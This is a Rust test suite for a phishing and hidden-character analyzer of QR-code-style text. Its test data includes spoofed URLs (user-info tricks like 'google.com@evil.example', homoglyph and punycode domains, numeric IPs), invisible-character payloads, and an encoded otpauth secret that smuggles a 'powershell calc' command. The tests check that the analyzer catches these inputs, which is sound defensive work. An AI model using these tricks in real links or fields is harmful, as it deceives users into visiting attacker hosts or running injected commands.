            ("SMSTO:1:報名https://example.com，名額30人。洽詢Email：請見官網。", None),
            ("SMSTO:1:下載https://example.com。支援Android 10以上。", None),
            ("SMSTO:1:官網https://example.com。LINE官方帳號請搜尋店名。", None),
            ("線上客服www.example.com。Email請見名片背面。", Some(Severity::Danger)),
            ("SMSTO:1:教學影片https://example.com。Wi-Fi密碼請洽櫃台。", None),
            ("SMSTO:1:產品https://example.com。USB充電，附保固卡。", None),
            ("SMSTO:1:請見https://example.com。OK！", None),
            ("SMSTO:1:新店開幕https://example.com。中國信託刷卡享5%回饋。", None),
            ("SMSTO:1:官網https://example.com。商店街1樓。", None),
            // a name that starts in the middle of a word: the scheme is read as `官網https`
            ("官網https://example.com。謝謝。", Some(Severity::Danger)),
            ("SMSTO:1:請見https://example.com，歡迎。LINE加入好友", None),
            ("SMSTO:1:請見https://example.com，歡迎。Email請洽客服", Some(Severity::Warn)),
            ("SMSTO:1:募集https://example.jp。〆切は12月24日です。", None),
            ("SMSTO:1:예약https://example.kr입니다.한국어안내는 전화로 주세요.", None),
        ];
        let mut out = Vec::new();
        for (s, want) in LIST {
            let a = analyze(s, false, Lang::En);
            if a.level() != *want {
                out.push(format!("{s:?}: {:?}", a.findings));
            }
        }
        assert!(out.is_empty(), "{}", out.join("\n"));
    }

    /// xorshift64
    fn random(seed: &mut u64, n: usize) -> usize {
        *seed ^= *seed << 13;
        *seed ^= *seed >> 7;
        *seed ^= *seed << 17;
        (*seed % n as u64) as usize
    }

    /// Whatever stands between a trusted name and the '@', it is only a user name.
    #[test]
    fn nothing_before_the_at_sign_hides_the_host() {
        const CHARS: &[char] = &[
            'a', 'x', '0', '9', '.', ',', ';', ':', '!', '\'', '"', '(', ')', '[', ']', '{', '}', '<', '>', '|', '^', '`', '~', '*', '+', '=', '&', '$', '-', '_',
            '%', '@', '，', '。', '、', '；', '：', '！', '？', '（', '）', '「', '」', '．', '｡', '／', '＠', '…', '“', '”', '密', '登', 'の', 'カ', '한', 'ㄅ', 'é', '\u{0430}',
            '\u{FF41}', '\u{2215}', '\u{200B}', '\u{202E}', '\u{FE0F}', '😀',
        ];
        // what surrounds the URL, and the separators of that format
        const FORMATS: &[(&str, &str, &str)] = &[
            ("", "", ""),
            ("see ", "", ""),
            ("見", " 謝謝", ""),
            ("Login:", "", ""),
            ("\"", "\"", "\""),
            ("'", "'", "'"),
            ("BEGIN:VCARD\nURL:", "\nEND:VCARD", ""),
            ("BEGIN:VEVENT\nDESCRIPTION:", "\nEND:VEVENT", ""),
            ("MECARD:N:Bob;URL:", ";;", ";"),
            ("MATMSG:TO:a@example.com;BODY:", ";;", ";"),
            ("sms:1?body=", "", "&%"),
            ("SMSTO:1:", "", ""),
            ("mailto:a@example.com?body=", "", "&%"),
            ("bitcoin:1abc?message=", "&amount=1", "&%"),
            ("otpauth://totp/x?secret=ABC&issuer=", "", "&%"),
            ("https://example.com/ ", "", ""),
            ("https:\n//example.com/\n", "", ""),
        ];
        let mut seed = 0x5eed_0006;
        for n in 0..6000 {
            let (before, after, separators) = FORMATS[n % FORMATS.len()];
            let mut user = String::new();
            for _ in 0..1 + random(&mut seed, 5) {
                user.extend(Some(CHARS[random(&mut seed, CHARS.len())]).filter(|c| !separators.contains(*c)));
            }
            let s = format!("{before}https://google.com{user}@evil.example/{after}");
            let a = analyze(&s, false, Lang::En);
            assert!(a.findings.iter().any(|f| f.severity == Severity::Danger && f.text.contains("goes to “evil.example”")), "{s:?}: {:?}", a.findings);
        }
    }

    /// Text around a URL never makes its verdict milder.
    #[test]
    fn text_around_a_url_does_not_lower_its_level() {
        const URLS: &[&str] = &[
            "https://example.com",
            "http://example.com",
            "https://example.com:8080",
            "https://192.0.2.1",
            "http://3232235777",
            "https://0x7f.1:81",
            "https://google.com@evil.example",
            "https://\u{0430}pple.com",
            "https://xn--pple-43d.com",
            "https://xn--fiqs8s.example",
            "https://google.com/login",
            "https://google.com@evil.example/login",
            "https:\\\\evil.example/",
            "www.\u{0430}pple.com",
        ];
        const BEFORE: &[&str] = &["", "see ", "見", "請見：", "(", "（", "「", "\"", "'", "<", "[", "官網 ", "Visit:", "Hi, ", "😀 ", "50% "];
        const AFTER: &[&str] = &[
            "", " ", ",", ", ", "!", ")", ") ", ";", "\"", "'", ">", "]", ":", "，", "。", "、", "；", "：", "！", "？", "）", "」", "”", "歡迎", "加入LINE", "謝謝。", "。感謝您！", "。謝謝。」",
            " now", " 或電洽", "（24小時）", "，02-1234", "\n", "のサイト", "안내",
        ];
        let mut seed = 0x5eed_0007;
        for _ in 0..6000 {
            let url = URLS[random(&mut seed, URLS.len())];
            let mut s = format!("{}{url}", BEFORE[random(&mut seed, BEFORE.len())]);
            for _ in 0..random(&mut seed, 4) {
                s.push_str(AFTER[random(&mut seed, AFTER.len())]);
            }
            // as the whole content, a URL with a space in the host is checked with that space
            if s.starts_with(url) && s.trim().contains(' ') {
                continue;
            }
            let (alone, within) = (analyze(url, false, Lang::En), analyze(&s, false, Lang::En));
            assert!(within.level() >= alone.level(), "{s:?}: {:?}, alone: {:?}", within.findings, alone.findings);
        }
    }

    #[test]
    fn text_after_a_spoofed_host_does_not_hide_it() {
        // the host is the last thing in these
        let ends = |s: &&&str| {
            let url = ["://", "www.", "https:", "http:"].iter().filter_map(|p| s.to_ascii_lowercase().rfind(p).map(|n| n + p.len())).max();
            url.is_some_and(|n| !s[n..].contains(['/', '\\', '?', '#', ' ', '\n', ';']))
        };
        let attacks: Vec<&&str> = ATTACKS.iter().filter(ends).collect();
        assert!(attacks.len() > 60, "{}", attacks.len());
        let mut out = Vec::new();
        for attack in attacks {
            for tail in ["，謝謝", "」", "！", "登入", "。謝謝", "）", " 謝謝"] {
                // `。公司登入` is text like `。公司地址`
                if tail == "登入" && CJK_TLDS.iter().any(|t| attack.strip_suffix(*t).is_some_and(|s| s.ends_with(['。', '｡']))) {
                    continue;
                }
                let s = format!("{attack}{tail}");
                let a = analyze(&s, false, Lang::En);
                // `evil.com登入` after text: only a word that is read as part of the address
                let caution = *tail == *"登入" && a.findings.iter().any(|f| f.text.contains("read as part"));
                if a.level() != Some(Severity::Danger) && !caution {
                    out.push(format!("{s:?}: {:?}", a.findings));
                }
            }
        }
        assert!(out.is_empty(), "{}", out.join("\n"));
    }

    /// `L`: Latin letter, `D`: digit or '-', `H`: Han and Bopomofo, `K`: Kana, `G`: Hangul,
    /// `X`: other letters, `P`: anything else.
    fn script(c: char) -> char {
        match c {
            'a'..='z' | 'A'..='Z' => 'L',
            '0'..='9' | '-' => 'D',
            _ if !c.is_alphanumeric() => 'P',
            '\u{3005}'..='\u{3007}' | '\u{3105}'..='\u{312F}' | '\u{3400}'..='\u{9FFF}' | '\u{F900}'..='\u{FAFF}' | '\u{20000}'..='\u{3FFFF}' => 'H',
            '\u{3041}'..='\u{30FF}' | '\u{31F0}'..='\u{31FF}' => 'K',
            '\u{AC00}'..='\u{D7A3}' => 'G',
            _ => 'X',
        }
    }

    /// The cuts that `reach` leaves out: scripts before and after the cut, and an example.
    /// Each gives an existing CJK top-level domain, but is text where a sentence may start.
    const LEFT_OUT: &[(&str, &str, &str)] = &[
        // CJK text followed by a digit or '-'
        ("HKG", "D", "公司2樓"),
        ("HKG", "D", "公司-請登入"),
        // Han next to Kana or Hangul
        ("H", "KG", "公司のご案内"),
        ("KG", "H", "コム登入"),
        // a top-level domain followed directly by CJK text
        ("H", "H", "公司地址"),
        ("K", "KG", "コムサイト"),
        ("G", "KG", "한국어안내"),
    ];

    #[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
    enum Reach {
        No,
        /// Only a Latin word that starts a sentence and runs into CJK text.
        Caution,
        Host,
    }

    /// Whether a reader that stops at punctuation or where the script changes, anywhere in
    /// `authority`, gets a host that can exist and is not the ASCII domain at the start.
    /// Tries every cut except `LEFT_OUT`, apart from the code under test.
    fn reach(authority: &str) -> Reach {
        let ignored = |c: &char| matches!(c, '\u{AD}' | '\u{200B}'..='\u{200D}' | '\u{2060}' | '\u{FE00}'..='\u{FE0F}' | '\u{180B}'..='\u{180F}' | '\t' | '\r' | '\n');
        let name: Vec<char> = authority.chars().filter(|c| !ignored(c)).map(|c| if c == '\u{FE12}' { '.' } else { c }).nfkc().collect();
        let dot = |c: char| matches!(c, '.' | '。');
        // number of characters in the domain at the start
        let first = authority.chars().take_while(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '.')).count();
        let cut = |n: usize| {
            let (a, b) = (script(name[n - 1]), name.get(n).map_or('P', |c| script(*c)));
            if a == 'P' || "LD".contains(a) && "LD".contains(b) || a == 'X' && b == 'X' {
                return Reach::No; // in the middle of a word, or no word
            }
            let start = name[..n].iter().rposition(|c| dot(*c)).map_or(0, |d| d + 1);
            let tld = name[start..n].iter().collect::<String>();
            let end = name[..start].iter().rposition(|c| !dot(*c)).map_or(0, |e| e + 1);
            let full_stop = name[end..start].iter().all(|c| *c == '。');
            let before = name[..end].iter().rev().take_while(|c| !dot(**c)).collect::<Vec<_>>(); // from its end
            let korean = before.first().is_some_and(|c| script(**c) == 'G');
            let sentence = full_stop || korean;
            if CJK_TLDS.contains(&tld.as_str()) {
                let left_out = LEFT_OUT.iter().any(|(x, y, _)| x.contains(a) && y.contains(b));
                return if left_out && (full_stop || korean && script(name[start]) == 'G') { Reach::No } else { Reach::Host };
            }
            let common = full_stop && b != 'X' && COMMON_WORDS.iter().any(|w| w.eq_ignore_ascii_case(&tld));
            if common || !tld.starts_with(|c: char| c.is_ascii_alphabetic()) || !tld.chars().all(|c| "LD".contains(script(c))) {
                Reach::No
            } else if sentence && !before.iter().all(|c| c.is_ascii()) && "HKG".contains(b) {
                Reach::Caution
            } else {
                Reach::Host
            }
        };
        (first + 1..=name.len()).map(cut).max().unwrap_or(Reach::No)
    }

    /// What the oracle leaves out is text after `。` and `｡`, and Hangul also after Hangul and any
    /// dot. It is a host after other dots.
    #[test]
    fn cuts_that_are_left_out_are_text_only_in_a_sentence() {
        for (_, _, label) in LEFT_OUT {
            for (before, want) in [("。", None), ("｡", None), ("，歡迎。", None), ("입니다.", if label.starts_with('한') { None } else { Some(Severity::Danger) }), ("，歡迎.", Some(Severity::Danger)), ("。登入．", Some(Severity::Danger)), ("。登入…", Some(Severity::Danger)), ("。登入\u{FE12}", Some(Severity::Danger))] {
                let host = format!("google.com{before}{label}");
                assert_eq!(reach(&host), if want.is_some() { Reach::Host } else { Reach::No }, "{host}");
                let a = analyze(&format!("see https://{host}"), false, Lang::En);
                assert_eq!(a.level(), want, "{host}: {:?}", a.findings);
            }
        }
    }

    #[test]
    fn a_host_after_the_first_domain_is_never_silent() {
        const DOTS: &[&str] = &["。", ".", "．", "｡", "…", "\u{FE12}"];
        const LABELS: &[&str] = &["登入", "secure", "evil", "公司", "안내", "ログイン", "a1", "歡迎", "xn--pple-43d", "登入a"];
        const TLDS: &[&str] = &["com", "cc", "example", "xn--55qx5d", "ｃｏｍ", "公司", "台灣", "한국", "コム", "ｺﾑ", "公\u{AD}司", "网络"];
        const TAILS: &[&str] = &[
            "", "，謝謝", "」", "！", "）", "。", "。謝謝", "。謝謝。", "；再見", "、還有", " 謝謝", ":443", ":443，謝謝", "：說明", "👍", "\"", ">", ",", ", bye", "”。", "…", "。02-1234-5678",
        ];
        const FORMATS: &[(&str, &str)] =
            &[("", ""), ("see ", ""), ("Login:", ""), ("SMSTO:1:請見", ""), ("sms:1?body=", "&x=1"), ("BEGIN:VCARD\nNOTE:", "\nEND:VCARD"), ("MECARD:NOTE:", ";;"), ("BEGIN:VEVENT\nDESCRIPTION:", "\nEND:VEVENT")];
        let mut seed = 0x5eed_0008;
        for n in 0..12_000 {
            let mut pick = |from: &[&'static str]| from[random(&mut seed, from.len())];
            let mut host = format!("{}{}", pick(&["google.com", "google.com", "google.com，歡迎", "google.com登入", "google.com:443"]), pick(DOTS));
            for _ in 0..n % 3 {
                host += pick(LABELS);
                host += pick(DOTS);
            }
            host += pick(TLDS);
            if host.is_ascii() {
                continue; // google.com.example, or google.com:443.example, which nobody can open
            }
            // after a letter, a name may go on in another script
            let tail = if n % 5 == 0 { pick(&["登入", "の", "안내"]) } else { pick(TAILS) };
            let (before, after) = FORMATS[n % FORMATS.len()];
            let scheme = pick(&["https://", "www."]);
            let s = format!("{before}{scheme}{host}{tail}{after}");
            let a = analyze(&s, false, Lang::En);
            // an invisible character is Danger wherever it is
            let level = a.findings.iter().filter(|f| !f.text.contains("invisible / control characters")).map(|f| f.severity).max();
            let says = |text: &str| a.findings.iter().any(|f| f.text.contains(text));
            // no text after a domain, but one name that goes on in another script: `google.com.公司`
            let one_name = host.trim_start_matches("google.com").trim_start_matches(":443").starts_with(['.', '…', '\u{FE12}']);
            match reach(&format!("{host}{tail}")) {
                Reach::Host => assert!(level == Some(Severity::Danger) || one_name && says("non-English characters"), "{s:?}: {:?}", a.findings),
                Reach::Caution => assert!(level == Some(Severity::Danger) || says("read as part of the address"), "{s:?}: {:?}", a.findings),
                Reach::No => assert!(n % 5 == 0, "the oracle misses {s:?}"),
            }
        }
    }

    /// A host name has 253 characters at most.
    #[test]
    fn a_word_far_after_the_domain_is_no_host() {
        for (n, want) in [(100, Some(Severity::Danger)), (300, None)] {
            let s = format!("https://example.com，{}。evil.example", "謝".repeat(n));
            assert_eq!(analyze(&s, false, Lang::En).level(), want, "{n}");
        }
    }

    #[test]
    fn a_word_after_the_text_is_a_caution() {
        let long = format!("https://example.com，歡迎。{}請洽客服", "a".repeat(60));
        let shown = format!("{}…", "a".repeat(40));
        for (s, word) in [
            ("https://example.com，歡迎。Email請洽客服", "Email"),
            ("https://example.com，歡迎｡Email請洽客服", "Email"),
            ("https://example.com，歡迎。Ｅｍａｉｌ請洽客服", "Email"),
            ("https://example.com，歡迎。App下載。Email請洽客服", "App"), // the first one
            ("SMSTO:1:請見https://example.com，歡迎。App下載", "App"),
            ("https://google.com。登入。cc謝謝", "cc"),
            ("https://example.com，歡迎\n。App下載", "App"), // only without the line break
            ("見 www.example.com。謝謝。Email請洽客服", "Email"),
            // Korean sentences end with '.'
            ("https://example.kr입니다.App안내", "App"),
            ("https://example.kr입니다.LINE추가", "LINE"),
            (long.as_str(), shown.as_str()),
        ] {
            for (lang, want) in [
                (Lang::En, format!("The text “{word}” after the domain may be read as part of the address")),
                (Lang::Zh, format!("網域後的文字「{word}」可能被視為網址的一部分")),
            ] {
                let a = analyze(s, false, lang);
                assert_eq!(a.level(), Some(Severity::Warn), "{s:?}: {:?}", a.findings);
                assert_eq!(a.findings.iter().filter(|f| f.text == want).count(), 1, "{s:?}: {:?}", a.findings);
            }
        }
    }

    /// The part before a top-level domain that exists is a host, however it is written.
    #[test]
    fn text_before_a_top_level_domain_is_a_host() {
        for tld in CJK_TLDS {
            assert!(tld.chars().all(is_cjk), "{tld}");
            let nfkd: String = tld.nfkd().collect();
            let hidden = |c: &str| tld.chars().flat_map(|t| [t.to_string(), c.to_string()]).collect::<String>();
            for form in [tld.to_string(), nfkd, hidden("\u{AD}"), hidden("\u{200B}"), hidden("\u{200D}"), hidden("\u{FE0F}"), hidden("\u{E0100}"), hidden("\u{180F}")] {
                for dot in ["。", ".", "．", "｡", "…", "\u{FE12}"] {
                    for end in ["", "/", ":443", ":443/x", ":", "。", ".", "｡:80", "\u{AD}.\u{200B}"] {
                        let s = format!("google.com，登入{dot}{form}{end}");
                        assert!(domain_before_text(s.split('/').next().unwrap()).is_none(), "{s:?}");
                        if form == *tld {
                            assert_eq!(analyze(&format!("see https://{s}"), false, Lang::En).level(), Some(Severity::Danger), "{s:?}");
                        }
                    }
                }
            }
        }
        for form in ["ｺﾑ", "ｸﾞｰｸﾞﾙ", "\u{2F2A}日", "⼤拿"] {
            let s = format!("google.com。登入。{form}");
            assert_eq!(domain_before_text(&s).is_none(), form != "\u{2F2A}日", "{s}");
            assert_eq!(reach(&s) == Reach::Host, form != "\u{2F2A}日", "{s}");
        }
    }

    /// Nothing that may follow a domain as text looks like a letter, digit or slash.
    #[test]
    fn text_characters_do_not_imitate_a_host() {
        for c in (0x80..=0x10FFFF).filter_map(char::from_u32).filter(|c| is_cjk(*c) || is_cjk_punctuation(*c)) {
            let same = lookalike(c);
            assert!(!same.is_some_and(|a| a.is_ascii_alphanumeric() || "/\\#@%".contains(a)), "{c} {same:?}");
            assert!(!is_hidden(c), "U+{:04X}", c as u32);
        }
        for c in "\u{2044}\u{2215}\u{29F8}\u{FF0F}\u{FF3C}\u{FF0E}\u{FF20}\u{FF03}\u{FF05}ａＺ０\u{0430}\u{3164}".chars() {
            assert!(!is_cjk(c) && !is_cjk_punctuation(c), "{c}");
        }
    }

    #[test]
    fn text_after_a_domain_is_no_finding() {
        for text in ["歡迎", "。感謝您的支持！", "，歡迎。謝謝。", "，謝謝。」", "，謝謝。）", "，每日9.5小時", "，謝謝.", "，LINE加入好友", "，歡迎。LINE加入好友", "。LINE", "｡ＬＩＮＥ官方帳號", "。WiFi密碼", "。wi-fi密碼", "。FAX：02-1234", "。Thanks", "。ok！", "公司", "台灣門市", "〆切", "。〆切", "입니다.한국어안내", "。안내.한국어안내", "（24小時）", "，02-1234", ",歡迎", "のサイト", "カード", "안내", "ㄅㄆ", "。", "）。", "：說明", "歡迎/"] {
            for (before, after) in [("", ""), ("see ", ""), ("Login:", ""), ("BEGIN:VCARD\nNOTE:", "\nEND:VCARD"), ("MECARD:NOTE:", ";;"), ("SMSTO:1:", ""), ("sms:1?body=", "&x=1")] {
                let s = format!("{before}https://example.com{text}{after}");
                let a = analyze(&s, false, Lang::En);
                assert!(a.findings.is_empty(), "{s:?}: {:?}", a.findings);
            }
        }
    }

    /// Marks are translated back over everything that was decoded, unfolded or unescaped.
    #[test]
    fn marks_point_at_the_original_text() {
        for (s, want) in [
            ("BEGIN:VCARD\nFN:王\\,\nURL:http://3232\n 235777\nEND:VCARD", "3232\n 235777"),
            ("sms:1?body=%E8%AB%8B%20http://3232235777%20x", "3232235777"),
            ("MECARD:N:a\\;b;URL:http\\://3232235777;;", "3232235777"),
            ("sms:1?body=https://%D0%B0.com", "%D0%B0"),
            ("sms:1?body=https%3A%2F%2F%67oogle%2Ecom%40evil.example", "%67oogle%2Ecom%40"),
            ("https:\n//example.com/x\nhttp://3232235777", "3232235777"),
        ] {
            let a = analyze(s, false, Lang::En);
            let units: Vec<u16> = a.display.encode_utf16().collect();
            let got: Vec<String> = a.highlights.iter().map(|&(s, l)| String::from_utf16(&units[s as usize..(s + l) as usize]).unwrap()).collect();
            assert_eq!(got, [want], "{s:?}");
        }
    }
}

#[cfg(test)]
mod secret_and_hidden_tests {
    use super::*;

    #[test]
    fn encoded_line_breaks_give_no_secret() {
        for v in ["ABC%0Apower%73hell%20calc%0A", "ABC%0D", "ABC%20DEF", "%09ABC", "ABC%1B[31m", "ABC%00", "ABC%7F", "ABC%C2%85", "ABC%E3%80%80D", "ABC%E2%80%A8D", "ABC\u{1b}D"] {
            let raw = format!("otpauth://totp/x?secret={v}&issuer=y");
            assert_eq!(extract_secret(&raw), None, "{v:?}");
            let a = analyze(&raw, false, Lang::En);
            assert!(a.secret.is_none() && a.is_secret, "{v:?}");
            // outside otpauth the display is still cleared automatically
            let a = analyze(&format!("client?secret={v}"), false, Lang::En);
            assert!(a.secret.is_none() && a.is_secret, "{v:?}");
        }
        assert_eq!(extract_secret("?secret=ABC%2BD%3D").as_deref(), Some("ABC+D="));
        assert!(!analyze("x?secret=&y=1", false, Lang::En).is_secret);
    }

    #[test]
    fn invisible_selectors_and_blanks_are_hidden() {
        for c in ['\u{FE00}', '\u{FE0D}', '\u{FE0E}', '\u{FE0F}', '\u{180B}', '\u{180C}', '\u{180D}', '\u{2800}'] {
            assert!(is_hidden(c), "{c:?}");
            let a = analyze(&format!("pay{c}ment"), false, Lang::En);
            assert_eq!(a.level(), Some(Severity::Danger), "{c:?}");
            assert_eq!(a.display, format!("pay⟦U+{:04X}⟧ment", c as u32));
            assert_eq!((a.copy_text.as_str(), a.removed_on_copy), ("payment", 1));
            assert_eq!(a.highlights, [(3, 8)]);
        }
        for c in ['\u{FDFF}', '\u{FE10}', '\u{27FF}', '\u{2801}', '\u{180A}'] {
            assert!(!is_hidden(c), "{c:?}");
        }
    }

    #[test]
    fn emoji_selectors_are_ordinary() {
        for s in ["❤️", "☎︎ 02-1234", "1️⃣2️⃣#️⃣*️⃣", "☀️☁️", "©️ 2026", "▶️", "🅿️", "🏖️ trip", "㊗️", "🇹🇼", "ℹ️ info", "⚠️https://example.com"] {
            let a = analyze(s, false, Lang::En);
            assert!(a.findings.is_empty(), "{s}: {:?}", a.findings);
            assert_eq!((a.display.as_str(), a.copy_text.as_str(), a.removed_on_copy), (s, s, 0));
            assert!(a.highlights.is_empty());
        }
    }

    #[test]
    fn selectors_that_carry_data_are_hidden() {
        for (s, copy, removed) in [
            ("❤\u{FE0F}\u{FE0F}", "❤\u{FE0F}", 1),
            ("❤\u{FE0F}\u{FE0E}\u{FE00}\u{E0100}x", "❤\u{FE0F}x", 3),
            ("❤\u{FE01}", "❤", 1),
            ("\u{FE0F}a", "a", 1),
            ("a\u{FE0F}", "a", 1),
            ("中\u{FE0F}", "中", 1),
            ("1\u{FE0F}", "1", 1),
            ("1\u{FE0E}\u{20E3}", "1\u{20E3}", 1),
            ("1\u{FE0F}\u{200B}\u{20E3}", "1\u{20E3}", 2),
            ("❤\u{200B}\u{FE0F}", "❤", 2),
        ] {
            let a = analyze(s, false, Lang::En);
            assert_eq!((a.copy_text.as_str(), a.removed_on_copy), (copy, removed), "{s:?}");
            assert_eq!(a.level(), Some(Severity::Danger), "{s:?}");
            assert_eq!(a.display.matches("⟦U+").count(), removed, "{s:?}");
            assert!(a.findings.iter().any(|f| f.text.contains(&format!("Contains {removed} invisible"))), "{s:?}");
            // copying removed everything: nothing is left to report
            assert!(analyze(copy, false, Lang::En).findings.is_empty(), "{s:?}");
        }
    }
}

#[cfg(test)]
mod wipe_tests {
    use super::*;
    use crate::wipe::probe::{leaks, MARK};

    /// The buffer for the lower-case text relies on this.
    #[test]
    fn lower_case_grows_by_half_at_most() {
        for c in '\0'..=char::MAX {
            assert!(c.to_lowercase().map(char::len_utf8).sum::<usize>() * 2 <= c.len_utf8() * 3, "{c:?}");
        }
    }

    #[test]
    fn no_copy_of_the_content_is_freed_unwiped() {
        for template in [
            "@",
            "text @ \u{202E}\u{0130}\u{FE0F}\r\n@",
            "https://example.com/?q=@",
            "https://@.example.com:81/",
            "https://user@@evil.example/",
            "https://@\u{0430}.example/",
            "https://\u{0430}@@.example\\",
            "http://xn--@-/",
            "https:\n//@.example/ @",
            "Login:https://@\u{0430}.example/ https://@\u{0430}.example/",
            "@:x",
            "ms-@:x",
            "@\u{0430}:x",
            "www.@\u{0430}.example",
            "mailto:me@@.example",
            "otpauth://totp/x?secret=@&issuer=y",
            "otpauth://totp/x?secret=%41@%0A",
            "otpauth://totp/x?secret=@%FF",
            "x?secret=@\u{200B}",
            "BEGIN:VCARD\r\nURL:http://@.example\r\nEND:VCARD",
            "https://a.example，x.－@",
            "WIFI:S:x;T:WPA;P:@;;",
            "BEGIN:VCARD\r\nNOTE:@\\,@\r\n @\r\nURL:https\\://@@.example\r\nEND:VCARD",
            "sms:1?body=@%20@%E3%80%82https://@%20",
        ] {
            // "@@" stands for a mark followed by a literal '@'
            let raw = template.replace("@@", "\0").replace('@', MARK).replace('\0', &format!("{MARK}@"));
            // long enough for every buffer to grow if it can
            for raw in [raw.clone(), raw + &"\u{200B}\n\u{0130}".repeat(300)] {
                for lang in [Lang::Zh, Lang::En] {
                    let ((), n) = leaks(|| analyze(&raw, true, lang).scrub());
                    assert_eq!(n, 0, "{template:?}");
                }
                let ((), n) = leaks(|| {
                    if let Some(mut s) = extract_secret(&raw) {
                        scrub(&mut s);
                    }
                });
                assert_eq!(n, 0, "{template:?}");
            }
        }
    }

    #[test]
    fn no_description_of_characters_is_freed_unwiped() {
        use crate::wipe::probe::leaks_of;
        for raw in ["https://\u{0430}\u{0435}\u{4E2D}.com", "x\u{200B}\u{202E}y", "https://xn--pple-43d.com", "mailto:a@\u{0430}.b"] {
            for lang in [Lang::Zh, Lang::En] {
                assert_eq!(leaks_of("U+", || analyze(raw, false, lang).scrub()).1, 0, "{raw:?}");
            }
        }
    }
}
